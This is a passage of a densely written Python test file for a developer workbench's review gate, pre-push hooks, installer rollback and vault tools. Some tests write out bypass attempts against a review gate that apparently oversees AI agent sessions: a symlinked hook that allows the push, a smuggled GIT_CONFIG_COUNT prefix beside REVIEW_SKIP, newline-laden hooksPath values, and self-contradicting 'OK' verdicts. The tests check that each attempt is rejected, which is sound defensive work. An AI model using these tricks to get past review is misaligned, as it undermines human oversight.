{}\n");_gac(repo,env,"fa2","feat_a.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes31)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-a");assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_g(real_git,repo,env,"checkout","-q","-b","perf-assets","origin/main");(repo/"assets").mkdir(exist_ok=True);(repo/"tools").mkdir(exist_ok=True)
 for idx_a in range(60):(repo/"assets"/f"mesh_{idx_a:02d}.glb").write_bytes(b"glTF\x00\x02\x00\x00"+bytes([idx_a]))
 for idx_t in range(15):(repo/"tools"/f"tool_{idx_t:02d}").write_text(f"#!/bin/sh\necho {idx_t}\n")
 _gac(repo,env,"many assets",".");cf_log=tp/"catfile-count.log";wrap_git_dir=tp/"count-git-bin";wrap_git_dir.mkdir();_stub(wrap_git_dir/"git",NL.join(["#!/usr/bin/env python3","import os, sys","if 'cat-file' in sys.argv:",f"    open({str(cf_log)!r}, 'a').write('1\\n')",f"os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])","",]),);old_path31=os.environ.get("PATH","");os.environ["PATH"]=f"{wrap_git_dir}:{old_path31}"
 try:t0_rd=_time31.perf_counter();_rl,_bd,_cd,_bo,_to,tr_oid=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD");dt_rd=_time31.perf_counter()-t0_rd
 finally:os.environ["PATH"]=old_path31
 cf_spawns=len(cf_log.read_text().splitlines())if cf_log.exists()else 0;assert cf_spawns<=2;assert dt_rd<3.0 and tr_oid;(repo/"huge_dump.json").write_text('{"x": "'+("A"*200_000)+'"}\n');_gac(repo,env,"huge dump","huge_dump.json");orig_max_c=cr_mod.MAX_CHARS;cr_mod.MAX_CHARS=16_000
 try:_rl2,bd2,_cd2,_bo2,_to2,tr_oid2=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD")
 finally:cr_mod.MAX_CHARS=orig_max_c
 assert tr_oid2=="" and "INCOMPLETE PATCH COVERAGE" in bd2
def test_r32_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for sp32 in(str(REPO),str(REPO/"lib")):
  if sp32 not in _sys.path:_sys.path.insert(0,sp32)
 import wbvault as _wbvault32;import wbverify as _wbv32;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");rg_sh=str(tp/".local/share/factorio-workbench/hooks/review-gate.sh");arch_mod=_load_script("arch_r32",REPO/"bin"/"wb-archive-lab");cr_mod=_load_script("cr_r32",REPO/"bin"/"cross-review");s32=tp/"s32-lab";s32.mkdir();(s32/"new.txt").write_text("NEW32\n");d32=tp/"vault/Plans/d32-out";d32.mkdir(parents=True);(d32/"old.txt").write_text("OLD32\n");st32_dir=tp/"st32"
 def _insert_in_displaced():stages=[p for p in(st32_dir/"archive-stage").iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;(stages[0]/"concurrent_child.txt").write_text("KEEP_CHILD\n")
 import io as _io32,contextlib as _cl32;err_buf32=_io32.StringIO();old_va32,old_h32,old_st32=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(st32_dir)
 try:
  with _cl32.redirect_stderr(err_buf32):rc_a32=arch_mod.main([str(s32),str(d32),"--overwrite"],_before_cleanup_hook=_insert_in_displaced)
 finally:
  for ek,ev in(("VAULT_DIR",old_va32),("HOME",old_h32),("FACTORIO_WB_STATE",old_st32)):
   if ev is None:os.environ.pop(ek,None)
   else:os.environ[ek]=ev
 assert rc_a32==0 and(d32/"new.txt").read_text()=="NEW32\n";kept_c=list(st32_dir.rglob("concurrent_child.txt"));assert kept_c and kept_c[0].read_text()=="KEEP_CHILD\n";assert "warning:" in err_buf32.getvalue().lower();tx_h32=tp/"tx-h32";tx_e32=dict(_ec(tx_h32),WB_INSTALL_TX_ID="live-tx-32");assert _rc0([str(REPO/"install.sh")],tx_e32);pend_f32=tx_h32/".cache/factorio-workbench/install-tx/pending.json";assert pend_f32.is_file();r_overlap=_run_t([str(REPO/"install.sh")],_ec(tx_h32));assert r_overlap.returncode!=0 and pend_f32.is_file();assert _rc0([str(REPO/"install.sh"),"check"],tx_e32)and not pend_f32.exists();bare=tp/"b32.git";repo=tp/"code/p32";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();orig_trk_pp="#!/bin/sh\nexit 0\n";_stub(repo/".githooks/pre-push",orig_trk_pp);(repo/"cube.glb").write_bytes(b"glTF_CUBE_V1");(repo/"scene_glb_manifest.json").write_text(json.dumps({"files":["cube.glb"]})+"\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");assert _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").write_bytes(b"CORRUPTED_ON_DISK");assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").unlink();assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];ext_f32=tp/"ext_cube.glb";ext_f32.write_bytes(b"glTF_CUBE_V1");(repo/"cube.glb").symlink_to(ext_f32);assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").unlink();(repo/"cube.glb").write_bytes(b"glTF_CUBE_V1");bad_ext_hd=tp/"ext_h1\next_h2";_g(real_git,repo,env,"config","--local","core.hooksPath",str(bad_ext_hd));assert _run_t([pp_bin,"install","--repo",str(repo)],env).returncode!=0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");bad_ghome=tp/"bad-ghome";bad_ghome.mkdir();_g(real_git,tp,dict(env,HOME=str(bad_ghome)),"config","--file",str(bad_ghome/".gitconfig"),"core.hooksPath","/tmp/gh1\n/tmp/gh2");raised_g32=False
 try:_wbv32.resolve_global_configured_hooks_dir(bad_ghome)
 except RuntimeError:raised_g32=True
 assert raised_g32;wt32=tp/"wt32-linked";_g(real_git,repo,env,"worktree","add","-q","-b","wt32-br",str(wt32),"main");_g(real_git,repo,env,"config","--local","core.hooksPath",str((repo/".githooks").resolve()));assert _rc0([pp_bin,"install","--repo",str(wt32)],env);assert(repo/".githooks/pre-push").read_text()==orig_trk_pp;assert not list((repo/".githooks").glob("pre-push.wb-chained*"));assert(repo/".git/wb-hooks/pre-push").is_file();_run_ok([pp_bin,"uninstall","--repo",str(wt32)],env,capture_output=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_stub(repo/".git/hooks/pre-push","#!/bin/sh\necho BLOCK_BY_ORIG >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);bak32=repo/".git/hooks/pre-push.wb-chained";bak32.unlink();ok_exe32=tp/"allow-push.sh";_stub(ok_exe32,"#!/bin/sh\nexit 0\n");bak32.symlink_to(ok_exe32);(repo/"c32.rs").write_text("pub fn c32() {}\n");_gac(repo,env,"c32","c32.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_sym_bak=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_sym_bak.returncode!=0 and "symlink" in r_sym_bak.stderr.lower();bak32.unlink();_stub(bak32,"#!/bin/sh\nexit 0\n");_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);(repo/".git/hooks/pre-push").unlink(missing_ok=True);_g(real_git,repo,env,"reset","--hard","origin/main");notes32=tp/"notes32.md";notes32.write_text("Addressed R1.\n");_g(real_git,repo,env,"checkout","-q","-b","feat-r1-bad","origin/main");(repo/"README.md").write_text("# v1\n");_gac(repo,env,"r1 bad","README.md")
 for bad_out in("No verdict header here","Verdict: ISSUES\n"):_stub(tp/".local/bin/codex",f"#!/bin/sh\ncat >/dev/null\nprintf {bad_out!r}\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env)
 _stub(tp/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Still major at a:1\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes32)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-r1-bad");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat-r1-bad");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);_g(real_git,repo,env,"reset","--hard","origin/main");(repo/"README.md").write_text("# completely unrelated feature touching README\n");_gac(repo,env,"unrelated rewrite","README.md");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes32)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-r1-bad");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","-b","big-glbs","origin/main");big_pad=b"\x00"*(8_700_000)
 for gi in range(3):(repo/f"big_{gi}.glb").write_bytes(b"glTF\x00\x02"+bytes([gi])+big_pad)
 (repo/"extless_tool").write_text("#!/bin/sh\necho ok\n");_gac(repo,env,"big glbs",".");cf32=tp/"cf32.log";wg32=tp/"wg32";wg32.mkdir();_stub(wg32/"git",f"#!/usr/bin/env python3\nimport os, sys\nif 'cat-file' in sys.argv: open({str(cf32)!r}, 'a').write('1\\n')\nos.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])\n");old_p32=os.environ.get("PATH","");os.environ["PATH"]=f"{wg32}:{old_p32}"
 try:_r32,_b32,_c32,_bo32,_to32,tr32=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD")
 finally:os.environ["PATH"]=old_p32
 assert tr32 and len(cf32.read_text().splitlines())==1;up_bare=tp/"up32.git";_init_bare(up_bare,env);_g(real_git,repo,env,"remote","add","upstream",str(up_bare));_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","upstream","main");_g(real_git,repo,env,"config","remote.upstream.gh-resolved","base");_g(real_git,repo,env,"checkout","-q","-b","fork-feat","upstream/main");(repo/"fork.rs").write_text("pub fn fk() {}\n");_gac(repo,env,"fk","fork.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","upstream/main...HEAD"],env);_g(real_git,repo,env,"config","branch.fork-feat.merge","refs/heads/custom-other");rg_custom_m=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in rg_custom_m.stdout;_g(real_git,repo,env,"config","branch.fork-feat.merge","refs/heads/main");_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","upstream","upstream/main:refs/heads/fork-feat");rg_div_up=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in rg_div_up.stdout;_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","upstream",":refs/heads/fork-feat");_push_seed(repo,env,"fork-feat");rg_pub_fork=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert rg_pub_fork.stdout=="";vp32=tp/"vault32";(vp32/"Projects").mkdir(parents=True);(vp32/"Projects/T32.md").write_text("# T32\n\n## Next session (start here)\n\n### 2026-12-26\n- keep\n\n### 2026-12-20\n- arch\n");(vp32/"Projects/T32 - History.md").write_text("# T32 - History\n\n## Archived Next-Session Blocks\n\nUnparsed stray line\n```md\n### 2026-12-20\n- arch\n```\n");rc_vc32,msg_vc32=_wbvault32.compact_project(vp32,"T32");assert rc_vc32==2 and "ambig" in msg_vc32.lower()
def test_r33_reg(tmp_path:Path):
 c=tmp_path;import sys as _sys
 for s in(str(REPO),str(REPO/"lib")):
  if s not in _sys.path:_sys.path.insert(0,s)
 import install as inst_mod33;import wbvault as _wbvault33;import wbverify as _wbv33;j=_load_script("arch_r33",REPO/"bin"/"wb-archive-lab");t=_load_script("wbs_r33",REPO/"bin"/"wb-status");u=os.open("/",os.O_RDONLY|getattr(os,"O_DIRECTORY",0))
 try:assert j._is_dirfd_mount_crossing(u,"proc")is True
 finally:os.close(u)
 b=_ec(c);e=REAL_GIT;m=c/"code/pre-ptc-repo";m.parent.mkdir(parents=True,exist_ok=True);_g(e,c,b,"init","-q","-b","main",str(m));_stub(m/".git/hooks/push-to-checkout","#!/bin/sh\nexit 0\n");_inst_ok(b);assert _wbv33.find_shadowed_special_local_hooks(m)==[];assert _wbv33._is_active_managed_pre_push(m/".git/hooks/pre-push");g=c/"s33-lab";g.mkdir();(g/"new.txt").write_text("NEW33\n");f=c/"vault/Plans/d33-out";(f/"mounted_sub").mkdir(parents=True);(f/"mounted_sub/mnt_file.txt").write_text("MOUNTED_DATA\n");v=c/"st33";orig_mc=j._is_dirfd_mount_crossing;_x,aa,_y=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(c/"vault"),str(c),str(v)
 try:j._is_dirfd_mount_crossing=lambda pfd,nm,*a:(nm=="mounted_sub")or orig_mc(pfd,nm,*a);_r=j.main([str(g),str(f),"--overwrite"]);assert _r==2 and(f/"mounted_sub/mnt_file.txt").read_text()=="MOUNTED_DATA\n";active_mnt=[False];j._is_dirfd_mount_crossing=lambda pfd,nm,*a:(active_mnt[0]and nm=="mounted_sub")or orig_mc(pfd,nm,*a);_p=j.main([str(g),str(f),"--overwrite"],_before_cleanup_hook=lambda:active_mnt.__setitem__(0,True));assert _p==0;assert list(v.rglob("mnt_file.txt"))
 finally:
  j._is_dirfd_mount_crossing=orig_mc
  for w,x in(("VAULT_DIR",_x),("HOME",aa),("FACTORIO_WB_STATE",_y)):
   if x is None:os.environ.pop(w,None)
   else:os.environ[w]=x
 n=_lbin(c,"cross-review");af=_lbin(c,"wb-git-pre-push");y=str(c/".local/share/factorio-workbench/hooks/review-gate.sh");_stub_cdx_ok(c);z=c/"plan33.md";z.write_text("# Plan\n");assert _rc0([n,"--reviewer","codex","--kind","plan","--goal","p","--file",str(z)],dict(b,CLAUDE_SESSION_ID="s33",ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER="antigravity"));_v=_run_t([y],dict(b,CLAUDE_SESSION_ID="s33"),input=json.dumps({"session_id":"s33","tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}));assert "deny" in _v.stdout;_j=_run_t([y],dict(b,ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER="antigravity"),input=json.dumps({"hookEventName":"PreToolUse","conversationId":"c33","toolCall":{"name":"run_command","args":{"CommandLine":"gh pr create --title t"}}}));assert "deny" in _j.stdout;_q=c/("d"*120)/("e"*120)/("f"*120)/("g"*120)/("h"*120);_q.mkdir(parents=True);p=_q/"real-pre-push";_stub(p,"#!/bin/sh\nexit 0\n");l=c/"hd33";l.mkdir();(l/"pre-push").symlink_to(p);o=c/"ext-h33";o.mkdir();_stub(o/"pre-push","#!/bin/sh\nexit 0\n");_wbv33.install_pre_push_hook_at(l,af,external_hooks_dir=str(o));assert(l/"pre-push").stat().st_size>1100;al,am=_wbv33._read_recorded_chained_kind_and_target(l/"pre-push");assert al=="symlink" and am==str(p);assert _wbv33._read_recorded_external_hooks_dir(l/"pre-push")==str(o);ak=c/"b33.git";d=c/"code/p33";_init_bare(ak,b);_g(e,c,b,"init","-q","-b","main",str(d));_setup_repo_cfg(d,ak,b);(d/"small.rs").write_text("pub fn s() {}\n");_gac(d,b,"init",".");_push_seed(d,b,"main");_g(e,d,b,"checkout","-q","-b","feat33","origin/main");(d/"small.rs").write_text("pub fn s2() {}\n");_gac(d,b,"s2","small.rs");_stub(c/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Major\\n- Contradictory major at small.rs:1\\n'\n");assert _rc0([n,"--reviewer","codex","--kind","code","--goal","g","--repo",str(d),"--diff","origin/main...HEAD"],b);_g(e,d,b,"checkout","-q","main");_g(e,d,b,"merge","--ff-only","feat33");assert _run_t([e,"-C",str(d),"push","origin","main"],b).returncode!=0;_g(e,d,b,"reset","--hard","origin/main");_g(e,d,b,"checkout","-q","feat33");_stub(c/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Item at small.rs:1\\n'\n")
 assert _rc0([n,"--reviewer","codex","--kind","code","--goal","g","--repo",str(d),"--diff","origin/main...HEAD"],b);(d/"new_subsystem.rs").write_text("pub fn big_unreviewed_expansion() {}\n");_gac(d,b,"expand","new_subsystem.rs");_u=c/"notes33.md";_u.write_text("Notes.\n");assert _rc0([n,"--reviewer","codex","--kind","code","--goal","g","--repo",str(d),"--diff","origin/main...HEAD","--round","2","--notes",str(_u)],b);_g(e,d,b,"checkout","-q","main");_g(e,d,b,"merge","--ff-only","feat33");assert _run_t([e,"-C",str(d),"push","origin","main"],b).returncode!=0;h=c/"vault33";(h/"Projects").mkdir(parents=True);(h/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-26\n- newest\n\n### 2026-12-18\n- older restored\n");(h/"Projects/Chron - History.md").write_text("# Chron - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-22\n- middle existing\n");ag,_=_wbvault33.compact_project(h,"Chron");assert ag==0;_z=(h/"Projects/Chron - History.md").read_text();assert _z.index("2026-12-22")<_z.index("2026-12-18");(h/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-27\n- top\n\n### 2026-12-24\n- next\n");assert _wbvault33.compact_project(h,"Chron")[0]==0;(h/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n- **2026-12-28 | Bullet**\n- **2026-12-25 | Mixed bullet**\n");assert _wbvault33.compact_project(h,"Chron")[0]==2;k=c/"shared33.json";k.write_text('{"v": 1}\n');inst_mod33._ACTIVE_PRE_SNAPSHOT={str(k):inst_mod33._snapshot_single_path(k)};inst_mod33._ACTIVE_POST_STATES={}
 try:
  k.write_text('{"v": 2}\n');inst_mod33._record_post_state(k);k.write_text('{"v": 999}\n');_k=False
  try:inst_mod33._assert_shared_config_unchanged(k)
  except RuntimeError:_k=True
  assert _k
 finally:inst_mod33._ACTIVE_PRE_SNAPSHOT=None;inst_mod33._ACTIVE_POST_STATES=None
 i=c/"fake-snap";(i/"bin").mkdir(parents=True);q=i/"bin/blender";_stub(q,"#!/bin/sh\nexit 0\n")
 for ae,ver_s in(("rev1","4.3.0"),("rev2","4.4.0")):(i/"blender"/ae/"meta").mkdir(parents=True);(i/"blender"/ae/"meta/snap.yaml").write_text(f"name: blender\nversion: {ver_s}\n")
 r=i/"blender/current";r.symlink_to(i/"blender/rev1");ab=t._exe_fingerprint(str(q),snap_root=str(i));r.unlink();r.symlink_to(i/"blender/rev2");ac=t._exe_fingerprint(str(q),snap_root=str(i));assert ab!=ac
def test_r34_reg(tmp_path):
 b=tmp_path;import sys as _sys,time as _t34
 for t in(str(REPO),str(REPO/'lib')):
  if t not in _sys.path:_sys.path.insert(0,t)
 import wbclean as _wbclean34;import wbvault as _wbvault34;import wbverify as _wbv34;h=_load_script('arch_r34',REPO/'bin'/'wb-archive-lab');i=_load_script('cr_r34',REPO/'bin'/'cross-review');k=b/'m34';(k/'sub').mkdir(parents=True);(k/'sub/f.txt').write_text('MNT\n');_q=h._linux_statx_mnt_info;f=os.open(str(k),os.O_RDONLY|getattr(os,'O_DIRECTORY',0))
 try:h._linux_statx_mnt_info=lambda*a,**kw:(None,False);assert h._is_dirfd_mount_crossing(f,'sub')is True
 finally:h._linux_statx_mnt_info=_q;os.close(f)
 l=b/'h-rb34';m=_ec(l);j=REAL_GIT;c=l/'code/p-rb';c.parent.mkdir(parents=True,exist_ok=True);_g(j,b,m,'init','-q','-b','main',str(c));_stub(c/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_r=_run_t([str(REPO/'install.sh'),'--check-after'],dict(m,WB_SIMULATE_CHECK_FAIL='1'));assert _r.returncode!=0;assert not(l/'.local/bin/wb-git-pre-push').exists();assert not(c/'.git/hooks/pre-push').exists();assert not(c/'.git/hooks/.wb-preserved-hookspath.json').exists();assert _run_t([j,'-C',str(c),'config','--local','--get','core.hooksPath'],m).returncode!=0;assert(c/'.git/hooks/push-to-checkout').is_file();g=b/'h-lk34';n=_ec(g);o=g/'code/01-ok';p=g/'code/02-locked'
 for q in(o,p):q.parent.mkdir(parents=True,exist_ok=True);_g(j,b,n,'init','-q','-b','main',str(q));_stub(q/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n')
 (p/'.git/config.lock').write_text('locked\n');_n=_run_t([str(REPO/'install.sh')],n);(p/'.git/config.lock').unlink();assert _n.returncode!=0;assert not(g/'.gitconfig').exists()or 'hooksPath' not in(g/'.gitconfig').read_text();assert not(o/'.git/hooks/pre-push').exists();assert _run_t([j,'-C',str(o),'config','--local','--get','core.hooksPath'],n).returncode!=0
 for u in('Verdict: OK\n### Major\nThe installer deletes existing hooks.\n','Verdict: OK\nMajor: broken check at a.py:1\n','Verdict: OK\n**Major**\nProse finding without bullet.\n'):assert not i._is_consistent_ok(u);vt,hb,_=i.evaluate_review_verdict([i.ReviewerOutcome('codex','codex',None,'ok',u,'',0.1)],1,'gemini');assert vt=='issues' and hb is True
 assert i._changed_paths_for_range(str(c),'bad_rev_1','bad_rev_2')is None;d=b/'vault34';(d/'Projects').mkdir(parents=True);v='# MixRev\n\n## Next session (start here)\n\n- **2026-12-26 | Keep bullet**\n- **2026-12-20 | Older bullet**\n';w='# MixRev - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-28 Newer subheading\n- body\n';(d/'Projects/MixRev.md').write_text(v);(d/'Projects/MixRev - History.md').write_text(w);aa,_=_wbvault34.compact_project(d,'MixRev');assert aa==2;assert(d/'Projects/MixRev.md').read_text()==v and(d/'Projects/MixRev - History.md').read_text()==w;ab=_ec(b/'h34');_inst_ok(ab);ac=_lbin(b/'h34','wb-git-pre-push');e=b/'hd34';e.mkdir();x='/'.join(['seg_'+'x'*180]*12)+'/pre-push-real';(e/'pre-push').symlink_to(x);y=False
 try:_wbv34.install_pre_push_hook_at(e,ac)
 except(RuntimeError,ValueError):y=True
 assert y;assert(e/'pre-push').is_symlink()and os.readlink(e/'pre-push')==x;assert not list(e.glob('pre-push.wb-chained*'));r=b/'clean-h34';s=r/'.cache/factorio-workbench/install-tx';s.mkdir(parents=True);(s/'pending.json').write_text(json.dumps({'ts':_t34.time()-500.0,'tx_id':'old','home':str(r)}));_wbclean34.clean_dev_caches(home_dir=r,tmp_dir=b/'empty-t34',dry_run=True);assert not(s/'.tx.lock').exists();z=_load_script('rg_r34',REPO/'hooks'/'review-gate.py');assert z.handle({'tool':'shell','command':'GIT_CONFIG_COUNT=1 REVIEW_SKIP="x" gh pr create --title t'})is not None;assert z.handle({'tool':'shell','command':'REVIEW_SKIP="one-line fix" gh pr create --title t'})is None

def test_r35_reg(tmp_path):
 tp=tmp_path;import io as _io,sys as _sys
 for sp35 in(str(REPO),str(REPO/'lib')):
  if sp35 not in _sys.path:_sys.path.insert(0,sp35)
 import wbverify as _wbv35;arch_mod=_load_script('arch_r35',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r35',REPO/'bin'/'cross-review');rg_mod=_load_script('rg_r35',REPO/'hooks'/'review-gate.py');real_git=REAL_GIT;h_g=tp/'h-g35';env_g=_ec(h_g);ug=h_g/'user-ghooks';ug.mkdir(parents=True);_stub(ug/'pre-push',"#!/bin/sh\necho 'USER_GLOBAL_PP_REJECT' >&2\nexit 1\n");_stub(ug/'pre-commit',"#!/bin/sh\necho 'USER_GLOBAL_PC_REJECT' >&2\nexit 1\n");_run_ok([real_git,'config','--file',str(h_g/'.gitconfig'),'core.hooksPath',str(ug)],env_g);bare_g=tp/'bg35.git';_init_bare(bare_g,env_g);p_g=h_g/'code/p-glob';p_g.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_g,'init','-q','-b','main',str(p_g));_setup_repo_cfg(p_g,bare_g,env_g);(p_g/'a.txt').write_text('v1\n');_g(real_git,p_g,env_g,'add','a.txt');_g(real_git,p_g,env_g,'commit','--no-verify','-q','-m','init');_stub(p_g/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_inst_ok(env_g);assert _run_t([real_git,'-C',str(p_g),'config','--local','--get','core.hooksPath'],env_g).returncode!=0;(p_g/'a.txt').write_text('v2\n');_g(real_git,p_g,env_g,'add','a.txt');r_pc=_run_t([real_git,'-C',str(p_g),'commit','-m','c2'],env_g);assert r_pc.returncode!=0 and 'USER_GLOBAL_PC_REJECT' in r_pc.stderr;_g(real_git,p_g,env_g,'commit','--no-verify','-q','-m','c2');r_pp=_run_t([real_git,'-C',str(p_g),'push','origin','main'],dict(env_g,REVIEW_SKIP='test'));assert r_pp.returncode!=0 and 'USER_GLOBAL_PP_REJECT' in r_pp.stderr;h_tx=tp/'h-tx35';env_tx=dict(_ec(h_tx),WB_INSTALL_TX_ID='tx35');p_tx=h_tx/'code/p-lockrb';p_tx.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_tx,'init','-q','-b','main',str(p_tx));_stub(p_tx/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env_tx).returncode==0;(p_tx/'.git/config.lock').write_text('locked\n');r_c1=_run_t([str(REPO/'install.sh'),'check'],dict(env_tx,WB_SIMULATE_CHECK_FAIL='1'));assert r_c1.returncode!=0 and(h_tx/'.local/bin/wb-git-pre-push').is_file();assert(h_tx/'.cache/factorio-workbench/install-tx/pending.json').is_file();(p_tx/'.git/config.lock').unlink();r_c2=_run_t([str(REPO/'install.sh'),'check'],env_tx);assert r_c2.returncode!=0 and(not(h_tx/'.local/bin/wb-git-pre-push').exists());assert not(p_tx/'.git/hooks/pre-push').exists()and(not(p_tx/'.git/hooks/.wb-preserved-hookspath.json').exists());assert _run_t([real_git,'-C',str(p_tx),'config','--local','--get','core.hooksPath'],env_tx).returncode!=0;assert not(h_tx/'.cache/factorio-workbench/install-tx/pending.json').exists();vt_e,hb_e,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok','Verdict: ISSUES\n### Major\n','',0.1)],2,'gemini',round2_eligible=True);assert vt_e=='issues' and hb_e is True;h_r2=tp/'h-r2e';env_r2=_ec(h_r2);_inst_ok(env_r2);cr_r2=_lbin(h_r2,'cross-review');bare_r2=tp/'br2e.git';_init_bare(bare_r2,env_r2);p_r2=h_r2/'code/p-r2e';p_r2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tp,env_r2,'init','-q','-b','main',str(p_r2));_setup_repo_cfg(p_r2,bare_r2,env_r2);(p_r2/'x.txt').write_text('1\n');_gac(p_r2,env_r2,'c1','.');_push_seed(p_r2,env_r2,'main');(p_r2/'x.txt').write_text('2\n');_gac(p_r2,env_r2,'c2','.');_stub(h_r2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix x.txt:1\\n'\n");assert _rc0([cr_r2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_r2),'--diff','origin/main...HEAD','--round','1'],env_r2);notes_r2=tp/'r2e-notes.md';notes_r2.write_text('Resolved Major 1.\n');_stub(h_r2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");assert _rc0([cr_r2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_r2),'--diff','origin/main...HEAD','--round','2','--notes',str(notes_r2)],env_r2);assert _run_t([real_git,'-C',str(p_r2),'push','origin','main'],env_r2).returncode!=0
 for bad_ok in('Verdict: OK trailing caveat','Verdict: OK\nI found a major issue in install.py that deletes user files.','Verdict: OK\nUnexplained commentary about install.py:42.','Verdict: OK\n### Major\n'):assert not cr_mod._is_consistent_ok(bad_ok);vt_b,hb_b,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok',bad_ok,'',0.1)],1,'gemini');assert vt_b=='issues' and hb_b is True
